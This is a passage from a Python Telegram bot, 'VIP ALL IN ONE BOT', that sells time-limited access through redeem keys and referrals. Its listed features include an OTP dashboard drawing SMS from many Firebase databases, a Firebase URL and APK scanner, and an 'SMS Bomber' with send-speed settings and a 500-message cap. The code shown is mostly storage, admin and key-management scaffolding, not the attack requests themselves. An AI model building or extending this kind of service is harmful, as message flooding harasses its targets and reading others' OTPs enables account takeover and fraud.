#!/usr/bin/env python3
"""
VIP ALL IN ONE BOT — Combined Checker + OTP Dashboard
- Firebase URL Checker / Decode / Bulk / APK scan
- Multi-Firebase SMS Dashboard (40)
- Force Join + Captcha Verification
- Referral System (1 refer = 2 hours + ₹5 wallet)
- Channel leave → referrer access revoke
- Admin unlimited access
- SMS monitor + idle timeout
- Admin Gift Access / Broadcast / Export
"""

import os
import re
import json
import time
import asyncio
import logging
import gc
import random
import base64
import tempfile
import zipfile
import urllib.parse
import sys
import subprocess
import signal
import uuid
import shutil
from html import escape as html_escape

# ============================================================
# RAILWAY PERSISTENT STORAGE
# Mount a Railway Volume at /app/data.
# All relative bot data paths will then live on that persistent volume.
# Existing files/directories are copied once on first startup when present.
# ============================================================
DATA_DIR = os.getenv("DATA_DIR", "/app/data")
OLD_WORKING_DIR = os.getcwd()
os.makedirs(DATA_DIR, exist_ok=True)

_PERSISTENT_ITEMS = (
    "admins.json",
    "banned_users.json",
    "redeem_keys.json",
    "bomber_keys.json",
    "shared_files.json",
    "hosting_approved.json",
    "hosted_bots.json",
    "bomber_approved.json",
    "force_join_channels.json",
    "bot_users.json",
    "maintenance_mode.json",
    "global_firebases.json",
    "bomber_firebases.json",
    "global_devices_cache.json",
    "captcha_state.json",
    "referrals.json",
    "support_tickets.json",
    "join_requests.json",
    "checker_bot_users.json",
    "checker_user_databases.json",
    "vip_store.db",
    "vip_vote_data.json",
    "inf",
    "hosted_files",
    "store_stock_files",
)

for _item in _PERSISTENT_ITEMS:
    _source = os.path.join(OLD_WORKING_DIR, _item)
    _destination = os.path.join(DATA_DIR, _item)
    if os.path.exists(_source) and not os.path.exists(_destination):
        try:
            if os.path.isdir(_source):
                shutil.copytree(_source, _destination)
            else:
                shutil.copy2(_source, _destination)
        except OSError as _copy_error:
            logging.warning("Could not migrate %s to Railway volume: %s", _item, _copy_error)

os.chdir(DATA_DIR)
from collections import Counter
from datetime import datetime, timedelta
from typing import Optional, Dict, List, Tuple, Set

try:
    import psutil
except ImportError:
    psutil = None  # type: ignore

import aiohttp
import httpx
from telegram import (
    Bot,
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
)
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    ChatJoinRequestHandler,
    filters,
    ContextTypes,
)

# ============================================================
# CONFIG
# ============================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
if not BOT_TOKEN:
    raise RuntimeError("Set BOT_TOKEN as an environment variable before starting the bot.")
# Owner (super-admin) — hardcoded, cannot be removed. Only owner can add/remove admins.
OWNER_ID = 6361596911
ADMINS_FILE = os.getenv("ADMINS_FILE", "admins.json")
BANNED_USERS_FILE = os.getenv("BANNED_USERS_FILE", "banned_users.json")


def _load_admin_ids() -> set:
    ids = {OWNER_ID}
    try:
        with open(ADMINS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, list):
            for v in data:
                try:
                    ids.add(int(v))
                except (TypeError, ValueError):
                    pass
        elif isinstance(data, dict):
            for v in data.get("admins", []) or []:
                try:
                    ids.add(int(v))
                except (TypeError, ValueError):
                    pass
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return ids


def _save_admin_ids():
    try:
        # Never drop owner from file
        payload = sorted({int(x) for x in ADMIN_IDS} | {OWNER_ID})
        with open(ADMINS_FILE, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, indent=2)
    except OSError as exc:
        logger.warning("could not save admin ids: %s", exc)


def _load_banned_users() -> set:
    try:
        with open(BANNED_USERS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, list):
            return {int(v) for v in data}
        if isinstance(data, dict):
            return {int(v) for v in (data.get("banned") or [])}
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError, ValueError):
        pass
    return set()


def _save_banned_users():
    try:
        with open(BANNED_USERS_FILE, "w", encoding="utf-8") as fh:
            json.dump(sorted(BANNED_USERS), fh, indent=2)
    except OSError as exc:
        logger.warning("could not save banned users: %s", exc)


ADMIN_IDS = _load_admin_ids()
BANNED_USERS = _load_banned_users()


def is_owner(user_id: int) -> bool:
    return int(user_id) == OWNER_ID


def is_admin(user_id: int) -> bool:
    return int(user_id) in ADMIN_IDS


def is_banned(user_id: int) -> bool:
    return int(user_id) in BANNED_USERS


def add_admin_user(user_id: int) -> dict:
    """Only owner should call this. Owner cannot be re-added (already present)."""
    uid = int(user_id)
    if uid == OWNER_ID:
        return {"success": False, "reason": "owner"}
    if uid in ADMIN_IDS:
        return {"success": False, "reason": "already"}
    ADMIN_IDS.add(uid)
    _save_admin_ids()
    return {"success": True, "reason": "ok"}


def remove_admin_user(user_id: int) -> dict:
    """Only owner should call this. Owner cannot be removed."""
    uid = int(user_id)
    if uid == OWNER_ID:
        return {"success": False, "reason": "owner"}
    if uid not in ADMIN_IDS:
        return {"success": False, "reason": "not_admin"}
    ADMIN_IDS.discard(uid)
    _save_admin_ids()
    return {"success": True, "reason": "ok"}


def ban_user(user_id: int) -> dict:
    uid = int(user_id)
    if uid == OWNER_ID:
        return {"success": False, "reason": "owner"}
    if uid in ADMIN_IDS and uid != OWNER_ID:
        # Allow banning other admins only by owner (caller must enforce)
        pass
    if uid in BANNED_USERS:
        return {"success": False, "reason": "already"}
    BANNED_USERS.add(uid)
    _save_banned_users()
    return {"success": True, "reason": "ok"}


def unban_user(user_id: int) -> dict:
    uid = int(user_id)
    if uid not in BANNED_USERS:
        return {"success": False, "reason": "not_banned"}
    BANNED_USERS.discard(uid)
    _save_banned_users()
    return {"success": True, "reason": "ok"}


TG_GATEWAY = f"https://api.telegram.org/bot{BOT_TOKEN}"

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s",
)
logger = logging.getLogger("VIPAllInOne")

# ============================================================
# CONSTANTS
# ============================================================
FB_REQUEST_TIMEOUT = 10
FB_RETRY_MAX = 1
FB_RETRY_BACKOFF = 1.2
FB_CLIENTS_MAX_BYTES = 50 * 1024 * 1024
FB_MESSAGES_LIMIT = 5
MAX_FIREBASES = 1100
CLEANUP_INTERVAL = 60
SMS_MONITOR_INTERVAL = 1
SMS_MONITOR_DURATION = 300
SMS_MONITOR_IDLE_TIMEOUT = 600  # 10 minutes no button tap → auto stop
ADMIN_PANEL_EDIT_INTERVAL = 5
WELCOME_IMAGE_URL = "https://d.uguu.se/LjUdiXJtgoFB.png"

# ============================================================
# PREMIUM / CUSTOM EMOJI (Telegram custom_emoji_id)
# ============================================================
PE = {
    "announce": "5424818078833715060",   # 📢
    "fireheart": "5258417847352199367",  # ❤‍🔥
    "diamond": "5258457030338844822",    # 💎
    "cool": "6204263190319081111",       # 😎
    "laugh": "6217725679409040232",      # 😂
    "check": "6298670698948724690",      # ✅
    "vip": "6219549292458150316",        # Vip
    "party": "6289549584276392140",      # 🥳
    "star": "5370784581341422520",       # ⭐
    "online": "5188234920639632382",     # 🟢
    "tada": "5193209274452425995",       # 🎉
    "zap": "5199785165735367039",        # ⚡
    "warn": "5447644880824181073",       # ⚠️
    "alert": "6325465685648475757",      # 🚨
    "red": "6278097874320365653",        # 🔴
    "key": "5307843983102204243",        # 🔑
    "crown": "6057868409696165778",      # 👑
    "eyes": "6098136562774579060",       # 👀
    "chart": "5231200819986047254",      # 📊
    "unlock": "5296369303661067030",     # 🔓
    "lock": "5296369303661067030",       # 🔒 (same pack)
    "plane": "5372849966689566579",      # ✈️
    "fire": "5289722755871162900",       # 🔥
    "pumpkin": "5368309348739074032",    # 🎃
    "back": "5352759161945867747",       # 🔙
    "rocket": "5372917041193828849",     # 🚀
    "gift": "5359664288241829619",       # 🎁
    "bell": "6206508629286196237",       # 🔔
    "hourglass": "6206118633370818254",  # ⌛
    "mail": "6206112371308500200",       # ✉️
    "search": "6206446249181189526",     # 🔍
    "free": "6203750195130274981",       # 🆓
    "cross": "6206110936789423908",      # ❌
    "down": "6204177183598974956",       # ⬇️
    "flag": "6206259022966822614",       # 🚩
    "heartfire": "6206041890895172990",  # ❤️‍🔥
    "pin": "6206190608432764318",        # 📌
    "shield": "6203944611119897090",     # 🛡
}

# Fallback unicode when custom emoji not rendered
PE_FALLBACK = {
    "announce": "📢",
    "fireheart": "❤‍🔥",
    "diamond": "💎",
    "cool": "😎",
    "laugh": "😂",
    "check": "✅",
    "vip": "Vip",
    "party": "🥳",
    "star": "⭐",
    "online": "🟢",
    "tada": "🎉",
    "zap": "⚡",
    "warn": "⚠️",
    "alert": "🚨",
    "red": "🔴",
    "key": "🔑",
    "crown": "👑",
    "eyes": "👀",
    "chart": "📊",
    "unlock": "🔓",
    "lock": "🔒",
    "plane": "✈️",
    "fire": "🔥",
    "pumpkin": "🎃",
    "back": "🔙",
    "rocket": "🚀",
    "gift": "🎁",
    "bell": "🔔",
    "hourglass": "⌛",
    "mail": "✉️",
    "search": "🔍",
    "free": "🆓",
    "cross": "❌",
    "down": "⬇️",
    "flag": "🚩",
    "heartfire": "❤️‍🔥",
    "pin": "📌",
    "shield": "🛡",
}


def pe(name: str) -> str:
    """HTML custom emoji tag for messages (parse_mode=HTML)."""
    eid = PE.get(name)
    fb = PE_FALLBACK.get(name, "")
    if not eid:
        return fb
    return f'<tg-emoji emoji-id="{eid}">{fb}</tg-emoji>'


def pe_id(name: str) -> str:
    """Raw custom_emoji_id for button icons."""
    return PE.get(name, "")


# Referral
REFERRAL_HOURS = 2
REFERRAL_SECONDS = REFERRAL_HOURS * 3600
REFERRAL_WALLET_RUPEES = 5.0

# Gift
GIFT_ACCESS_MAX_HOURS = 24 * 365  # 1 year max per gift

# Redeem keys
REDEEM_KEYS_FILE = os.getenv("REDEEM_KEYS_FILE", "redeem_keys.json")
BOMBER_KEYS_FILE = os.getenv("BOMBER_KEYS_FILE", "bomber_keys.json")
DEFAULT_KEY_HOURS = 24
DEFAULT_KEY_MAX_USES = 1

# Shared files
SHARED_FILES_FILE = os.getenv("SHARED_FILES_FILE", "shared_files.json")

# Bot Hosting (admin-approved users only)
HOST_DIR = os.getenv("HOST_DIR", "hosted_files")
HOSTING_APPROVED_FILE = os.getenv("HOSTING_APPROVED_FILE", "hosting_approved.json")
HOSTED_BOTS_FILE = os.getenv("HOSTED_BOTS_FILE", "hosted_bots.json")
HOST_BOT_LIMIT = int(os.getenv("HOST_BOT_LIMIT", "5"))  # max scripts per approved user
HOST_MAX_LOG_MB = 5
os.makedirs(HOST_DIR, exist_ok=True)

# SMS Bomber (admin-approved only)
BOMBER_APPROVED_FILE = os.getenv("BOMBER_APPROVED_FILE", "bomber_approved.json")
BOMBER_SEND_DELAY_FAST = 0.05
BOMBER_SEND_DELAY_MEDIUM = 0.2
BOMBER_SEND_DELAY_SLOW = 0.5
BOMBER_DEFAULT_SPEED = BOMBER_SEND_DELAY_MEDIUM
BOMBER_MAX_COUNT = 500
BOMBER_PROGRESS_INTERVAL = 1.0

# Files
FORCE_JOIN_FILE = os.getenv("FORCE_JOIN_FILE", "force_join_channels.json")
USER_IDS_FILE = os.getenv("USER_IDS_FILE", "bot_users.json")
MAINTENANCE_FILE = os.getenv("MAINTENANCE_FILE", "maintenance_mode.json")
GLOBAL_FB_FILE = os.getenv("GLOBAL_FB_FILE", "global_firebases.json")
BOMBER_FB_FILE = os.getenv("BOMBER_FB_FILE", "bomber_firebases.json")
GLOBAL_DEVICE_CACHE_FILE = os.getenv("GLOBAL_DEVICE_CACHE_FILE", "global_devices_cache.json")
MAX_BOMBER_FIREBASES = int(os.getenv("MAX_BOMBER_FIREBASES", "1100"))
CAPTCHA_STATE_FILE = os.getenv("CAPTCHA_STATE_FILE", "captcha_state.json")
REFERRAL_DB_FILE = os.getenv("REFERRAL_DB_FILE", "referrals.json")
TICKETS_FILE = os.getenv("TICKETS_FILE", "support_tickets.json")
JOIN_REQUESTS_FILE = os.getenv("JOIN_REQUESTS_FILE", "join_requests.json")

ACCESS_CHECK_INTERVAL = 30
ADMIN_DEVICE_REFRESH_INTERVAL = 180

DEFAULT_CHANNELS = [
    {"id": "@VIP_PANEL_DISCUSSION", "label": "@VIP_PANEL_DISCUSSION", "url": "https://t.me/VIP_PANEL_DISCUSSION"},
    {"id": "@VIP_PANNEL_CHANNEL", "label": "@VIP_PANNEL_CHANNEL", "url": "https://t.me/VIP_PANNEL_CHANNEL"},
]

# Checker-specific files / state
CHECKER_USERS_FILE = "checker_bot_users.json"
CHECKER_USER_DBS_FILE = "checker_user_databases.json"
USER_DBS_LOCK = asyncio.Lock()
CHECKER_LOG_LOCK = asyncio.Lock()
ADMIN_LOGS: list = []
USER_MODES: Dict[int, Optional[str]] = {}  # None | "check" | "decode" | "otp"


# ============================================================
# FILE HELPERS
# ============================================================
def _is_private_invite_url(url: str) -> bool:
    u = (url or "").strip().lower()
    return ("t.me/+" in u) or ("t.me/joinchat/" in u) or ("telegram.me/+" in u)


def _channel_is_request(channel: dict) -> bool:
    """True when users must REQUEST join (private invite / join-request)."""
    if not isinstance(channel, dict):
        return False
    if channel.get("request") is True or channel.get("private") is True:
        return True
    cid = str(channel.get("id") or "")
    url = str(channel.get("url") or "")
    if cid.startswith("-100") or (cid.lstrip("-").isdigit() and not cid.startswith("@")):
        return True
    return _is_private_invite_url(url)


def _parse_channel_items(raw: str):
    """Parse channel list. Supports public @username and private id|label|invite."""
    channels = []
    for item in raw.split(","):
        item = item.strip()
        if not item:
            continue
        parts = [part.strip() for part in item.split("|", 2)]
        identifier = parts[0]
        label = parts[1] if len(parts) > 1 and parts[1] else identifier
        join_url = parts[2] if len(parts) > 2 and parts[2] else ""
        if not join_url:
            if identifier.startswith("@"):
                join_url = f"https://t.me/{identifier.lstrip('@')}"
            elif identifier.startswith("http"):
                join_url = identifier
        request_mode = _is_private_invite_url(join_url) or (
            str(identifier).startswith("-100") or str(identifier).lstrip("-").isdigit()
        )
        channels.append({
            "id": identifier,
            "label": label,
            "url": join_url,
            "request": bool(request_mode),
            "private": bool(request_mode),
        })
    return channels


def _normalize_channel_id(cid):
    """Normalize Telegram chat id: numeric private ids → int, @username → str."""
    if cid is None:
        return None
    if isinstance(cid, int):
        return cid
    s = str(cid).strip()
    if not s:
        return s
    if s.lstrip("-").isdigit():
        try:
            return int(s)
        except ValueError:
            return s
    if not s.startswith("@") and re.fullmatch(r"[A-Za-z0-9_]{5,32}", s):
        return f"@{s}"
    return s


def _normalize_channel_item(item: dict) -> Optional[dict]:
    if not isinstance(item, dict) or item.get("id") in (None, ""):
        return None
    cid = _normalize_channel_id(item.get("id"))
    url = str(item.get("url") or "").strip()
    label = str(item.get("label") or cid or "CHANNEL")
    request = bool(item.get("request") or item.get("private") or False)
    if not request:
        request = _is_private_invite_url(url) or (
            isinstance(cid, int) or str(cid).startswith("-100")
        )
    if not url and isinstance(cid, str) and cid.startswith("@"):
        url = f"https://t.me/{cid.lstrip('@')}"
    return {
        "id": cid,
        "label": label,
        "url": url,
        "request": bool(request),
        "private": bool(request),
    }


def _load_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if isinstance(saved, list):
            out = []
            for item in saved:
                norm = _normalize_channel_item(item) if isinstance(item, dict) else None
                if norm:
                    out.append(norm)
            if out:
                return out
    except (FileNotFoundError, json.JSONDecodeError, OSError):
        pass
    return [c for c in (_normalize_channel_item(x) for x in DEFAULT_CHANNELS) if c]


def _save_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "w", encoding="utf-8") as fh:
            json.dump(REQUIRED_CHANNELS, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save force-join channels: %s", exc)


def _load_user_ids():
    try:
        with open(USER_IDS_FILE, "r", encoding="utf-8") as fh:
            values = json.load(fh)
        return {int(value) for value in values}
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError, ValueError):
        return set()


def _save_user_ids():
    try:
        with open(USER_IDS_FILE, "w", encoding="utf-8") as fh:
            json.dump(sorted(known_users), fh)
    except OSError as exc:
        logger.warning("could not save user ids: %s", exc)


# Per-feature maintenance keys (global "all" is maintenance_mode)
FEATURE_MAINT_KEYS = ("checker", "otp", "files", "generate")
FEATURE_MAINT_LABELS = {
    "checker": "Checker",
    "otp": "Premium Dashboard",
    "files": "File Share",
    "generate": "Generate",
}


def _default_feature_maint() -> dict:
    return {k: False for k in FEATURE_MAINT_KEYS}


def _load_maintenance_mode() -> bool:
    try:
        with open(MAINTENANCE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return bool(saved.get("enabled", False)) if isinstance(saved, dict) else bool(saved)
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return False


def _load_feature_maintenance() -> dict:
    out = _default_feature_maint()
    try:
        with open(MAINTENANCE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if isinstance(saved, dict):
            feats = saved.get("features") or {}
            if isinstance(feats, dict):
                for k in FEATURE_MAINT_KEYS:
                    if k in feats:
                        out[k] = bool(feats[k])
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return out


def _save_maintenance_mode():
    try:
        with open(MAINTENANCE_FILE, "w", encoding="utf-8") as fh:
            json.dump(
                {
                    "enabled": maintenance_mode,
                    "features": {k: bool(feature_maintenance.get(k, False)) for k in FEATURE_MAINT_KEYS},
                },
                fh,
                indent=2,
            )
    except OSError as exc:
        logger.warning("could not save maintenance mode: %s", exc)


def is_feature_down(feature: str) -> bool:
    """True if global maintenance OR this feature is under maintenance."""
    if maintenance_mode:
        return True
    return bool(feature_maintenance.get(feature, False))


def feature_down_text(feature: str) -> str:
    label = FEATURE_MAINT_LABELS.get(feature, feature)
    if maintenance_mode:
        return _bold_blockquote(
            f"{pe('warn')} <b>BOT MAINTENANCE</b>\n\n"
            "The entire bot is temporarily offline.\n"
            "Please try again later.")
    return _bold_blockquote(
        f"{pe('warn')} <b>{html_escape(label)} MAINTENANCE</b>\n\n"
        "This feature is temporarily unavailable.\n"
        "Please try again in a few minutes.")


def _load_captcha_enabled() -> bool:
    try:
        with open(CAPTCHA_STATE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return bool(saved.get("enabled", True)) if isinstance(saved, dict) else True
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return True


def _save_captcha_enabled():
    try:
        with open(CAPTCHA_STATE_FILE, "w", encoding="utf-8") as fh:
            json.dump({"enabled": captcha_enabled}, fh)
    except OSError as exc:
        logger.warning("could not save captcha state: %s", exc)


def _load_global_firebases():
    try:
        with open(GLOBAL_FB_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, list):
            return []
        out = []
        for i, item in enumerate(saved):
            if isinstance(item, dict) and item.get("url"):
                u = str(item["url"]).strip().rstrip("/")
                while u.endswith(".json"):
                    u = u[:-5].rstrip("/")
                if "firebaseio.com" in u or "firebasedatabase.app" in u:
                    tag = str(item.get("tag") or f"FB{i + 1}")
                    out.append((u, tag))
        return out
    except Exception:
        return []


def _save_global_firebases():
    try:
        payload = [{"url": url, "tag": tag} for url, tag in global_fb_list]
        with open(GLOBAL_FB_FILE, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save global firebases: %s", exc)


def _retag_global_firebases():
    global global_fb_list
    global_fb_list = [(url, f"FB{i + 1}") for i, (url, _) in enumerate(global_fb_list)]

def _load_bomber_firebases():
    try:
        with open(BOMBER_FB_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, list):
            return []
        out = []
        for i, item in enumerate(saved):
            if isinstance(item, dict) and item.get("url"):
                u = str(item["url"]).strip().rstrip("/")
                while u.endswith(".json"):
                    u = u[:-5].rstrip("/")
                if "firebaseio.com" in u or "firebasedatabase.app" in u:
                    tag = str(item.get("tag") or f"BMB{i + 1}")
                    out.append((u, tag))
        return out
    except Exception:
        return []


def _save_bomber_firebases():
    try:
        payload = [{"url": url, "tag": tag} for url, tag in bomber_fb_list]
        with open(BOMBER_FB_FILE, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save bomber firebases: %s", exc)


def _retag_bomber_firebases():
    global bomber_fb_list
    bomber_fb_list = [(url, f"BMB{i + 1}") for i, (url, _) in enumerate(bomber_fb_list)]



# ============================================================
# GLOBAL STATE
# ============================================================
REQUIRED_CHANNELS = _load_required_channels()
maintenance_mode = _load_maintenance_mode()
feature_maintenance = _load_feature_maintenance()
captcha_enabled = _load_captcha_enabled()
global_fb_list = _load_global_firebases()
bomber_fb_list = _load_bomber_firebases()
_last_refresh_time: float = time.monotonic()

known_users = _load_user_ids()
user_access_state: Dict[int, bool] = {}
verified_access_users: Set[int] = set()

# ---- Referral DB ----
_referral_lock = asyncio.Lock()


def _load_referral_db() -> Dict[str, dict]:
    try:
        with open(REFERRAL_DB_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            return data
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {}


def _save_referral_db():
    try:
        with open(REFERRAL_DB_FILE, "w", encoding="utf-8") as fh:
            json.dump(REFERRAL_DB, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save referral db: %s", exc)


REFERRAL_DB: Dict[str, dict] = _load_referral_db()

# ============================================================
# REDEEM KEY SYSTEM
# ============================================================
_redeem_lock = asyncio.Lock()


def _load_redeem_keys() -> Dict[str, dict]:
    try:
        with open(REDEEM_KEYS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            return data
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {}


def _save_redeem_keys():
    try:
        with open(REDEEM_KEYS_FILE, "w", encoding="utf-8") as fh:
            json.dump(REDEEM_KEYS, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save redeem keys: %s", exc)


REDEEM_KEYS: Dict[str, dict] = _load_redeem_keys()


def _generate_key_code(prefix: str = "VIP") -> str:
    import secrets
    import string
    alphabet = string.ascii_uppercase + string.digits
    part = "".join(secrets.choice(alphabet) for _ in range(12))
    return f"{prefix}-{part[:4]}-{part[4:8]}-{part[8:12]}"


def create_redeem_key(hours: float, max_uses: int, created_by: int, note: str = "") -> str:
    """Admin creates a key. max_uses = how many different users can redeem it."""
    code = _generate_key_code()
    while code in REDEEM_KEYS:
        code = _generate_key_code()
    REDEEM_KEYS[code] = {
        "hours": float(hours),
        "max_uses": int(max_uses),
        "used_by": [],
        "created_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "created_by": created_by,
        "note": note or "",
        "active": True,
    }
    _save_redeem_keys()
    return code


async def redeem_key(user_id: int, code: str) -> dict:
    """
    Redeem a key for OTP access.
    Returns {success, reason, hours, remaining_slots, access_time}
    """
    code = (code or "").strip().upper()
    async with _redeem_lock:
        if not code or code not in REDEEM_KEYS:
            return {"success": False, "reason": "invalid"}
        key = REDEEM_KEYS[code]
        if not key.get("active", True):
            return {"success": False, "reason": "disabled"}
        used_by = list(key.get("used_by") or [])
        max_uses = int(key.get("max_uses") or 1)
        if user_id in used_by:
            return {"success": False, "reason": "already_used"}
        if len(used_by) >= max_uses:
            return {"success": False, "reason": "limit_reached", "max_uses": max_uses}
        hours = float(key.get("hours") or DEFAULT_KEY_HOURS)
        seconds = int(hours * 3600)
        grant_access(user_id, seconds)
        used_by.append(user_id)
        key["used_by"] = used_by
        remaining = max_uses - len(used_by)
        if remaining <= 0:
            key["active"] = False
        _save_redeem_keys()
        return {
            "success": True,
            "reason": "ok",
            "hours": hours,
            "remaining_slots": remaining,
            "max_uses": max_uses,
            "access_time": format_remaining_time(user_id),
        }


def list_active_keys(limit: int = 20) -> List[dict]:
    out = []
    for code, info in REDEEM_KEYS.items():
        used = len(info.get("used_by") or [])
        max_u = int(info.get("max_uses") or 1)
        out.append({
            "code": code,
            "hours": info.get("hours"),
            "used": used,
            "max_uses": max_u,
            "active": info.get("active", True) and used < max_u,
            "created_at": info.get("created_at", ""),
            "note": info.get("note", ""),
        })
    out.sort(key=lambda x: x.get("created_at") or "", reverse=True)
    return out[:limit]



# ============================================================
# BOMBER ACCESS KEYS (admin-generated, user redeem → bomber approve)
# ============================================================
_bomber_key_lock = asyncio.Lock()


def _load_bomber_keys() -> Dict[str, dict]:
    try:
        with open(BOMBER_KEYS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            return data
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {}


def _save_bomber_keys():
    try:
        with open(BOMBER_KEYS_FILE, "w", encoding="utf-8") as fh:
            json.dump(BOMBER_KEYS, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save bomber keys: %s", exc)


BOMBER_KEYS: Dict[str, dict] = _load_bomber_keys()


def _generate_bomber_key_code(prefix: str = "BMB") -> str:
    import secrets
    import string
    alphabet = string.ascii_uppercase + string.digits
    part = "".join(secrets.choice(alphabet) for _ in range(12))
    return f"{prefix}-{part[:4]}-{part[4:8]}-{part[8:12]}"


def create_bomber_key(max_uses: int, created_by: int, note: str = "") -> str:
    """Admin creates a bomber-only access key."""
    code = _generate_bomber_key_code()
    while code in BOMBER_KEYS:
        code = _generate_bomber_key_code()
    BOMBER_KEYS[code] = {
        "max_uses": int(max_uses),
        "used_by": [],
        "created_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "created_by": int(created_by),
        "note": note or "",
        "active": True,
        "scope": "bomber",
    }
    _save_bomber_keys()
    return code


async def redeem_bomber_key(user_id: int, code: str) -> dict:
    """Redeem bomber key → approve_bomber(user_id)."""
    code = (code or "").strip().upper()
    async with _bomber_key_lock:
        if not code or code not in BOMBER_KEYS:
            return {"success": False, "reason": "invalid"}
        key = BOMBER_KEYS[code]
        if not key.get("active", True):
            return {"success": False, "reason": "disabled"}
        used_by = list(key.get("used_by") or [])
        max_uses = int(key.get("max_uses") or 1)
        if int(user_id) in used_by:
            return {"success": False, "reason": "already_used"}
        if len(used_by) >= max_uses:
            return {"success": False, "reason": "limit_reached", "max_uses": max_uses}
        # grant bomber access
        if int(user_id) not in ADMIN_IDS:
            approve_bomber(int(user_id))
        used_by.append(int(user_id))
        key["used_by"] = used_by
        remaining = max_uses - len(used_by)
        if remaining <= 0:
            key["active"] = False
        _save_bomber_keys()
        return {
            "success": True,
            "reason": "ok",
            "remaining_slots": remaining,
            "max_uses": max_uses,
        }


def list_bomber_keys(limit: int = 20) -> List[dict]:
    out = []
    for code, info in BOMBER_KEYS.items():
        used = len(info.get("used_by") or [])
        max_u = int(info.get("max_uses") or 1)
        out.append({
            "code": code,
            "used": used,
            "max_uses": max_u,
            "active": info.get("active", True) and used < max_u,
            "created_at": info.get("created_at", ""),
            "note": info.get("note", ""),
        })
    out.sort(key=lambda x: x.get("created_at") or "", reverse=True)
    return out[:limit]


# ============================================================
# FILE SHARE SYSTEM
# ============================================================
def _load_shared_files() -> Dict[str, dict]:
    try:
        with open(SHARED_FILES_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, dict):
            return data
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return {}


def _save_shared_files():
    try:
        with open(SHARED_FILES_FILE, "w", encoding="utf-8") as fh:
            json.dump(SHARED_FILES, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save shared files: %s", exc)


SHARED_FILES: Dict[str, dict] = _load_shared_files()


def _generate_file_token() -> str:
    import secrets
    import string
    alphabet = string.ascii_lowercase + string.digits
    return "".join(secrets.choice(alphabet) for _ in range(10))


def register_shared_file(
    file_id: str,
    file_name: str,
    owner_id: int,
    file_size: int = 0,
    mime_type: str = "",
) -> str:
    token = _generate_file_token()
    while token in SHARED_FILES:
        token = _generate_file_token()
    SHARED_FILES[token] = {
        "file_id": file_id,
        "file_name": file_name or "file",
        "owner_id": owner_id,
        "file_size": file_size,
        "mime_type": mime_type or "",
        "created_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "downloads": 0,
    }
    _save_shared_files()
    return token


def get_shared_file(token: str) -> Optional[dict]:
    return SHARED_FILES.get((token or "").strip())


def bump_file_download(token: str):
    info = SHARED_FILES.get(token)
    if not info:
        return
    info["downloads"] = int(info.get("downloads") or 0) + 1
    _save_shared_files()


def build_file_share_link(token: str) -> str:
    return f"https://t.me/{BOT_USERNAME}?start=file_{token}"


_PHONE_PATTERNS = [
    re.compile(r'\b(?:\+91|91|0)?([6-9]\d{9})\b'),
    re.compile(r'\b(?:phone|mobile|number)[\s:]*([6-9]\d{9})\b', re.IGNORECASE),
    re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'),
    re.compile(r'(\+91[-\s]?[6-9][0-9]{9})'),
    re.compile(r'(?:\b91)([6-9][0-9]{9})\b'),
    re.compile(r'(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)'),
]


# ============================================================
# REFERRAL HELPERS
# ============================================================
def _ensure_user_record(user_id: int) -> dict:
    uid = str(user_id)
    if uid not in REFERRAL_DB:
        REFERRAL_DB[uid] = {
            "access_expires_at": 0.0,
            "referrals": [],
            "referred_by": None,
            "referral_count": 0,
            "expired_notified": False,
            "cooldown_until": 0.0,
            "captcha_verified": False,
        }
    else:
        rec = REFERRAL_DB[uid]
        rec.setdefault("access_expires_at", 0.0)
        rec.setdefault("referrals", [])
        rec.setdefault("referred_by", None)
        rec.setdefault("referral_count", len(rec.get("referrals", [])))
        rec.setdefault("expired_notified", False)
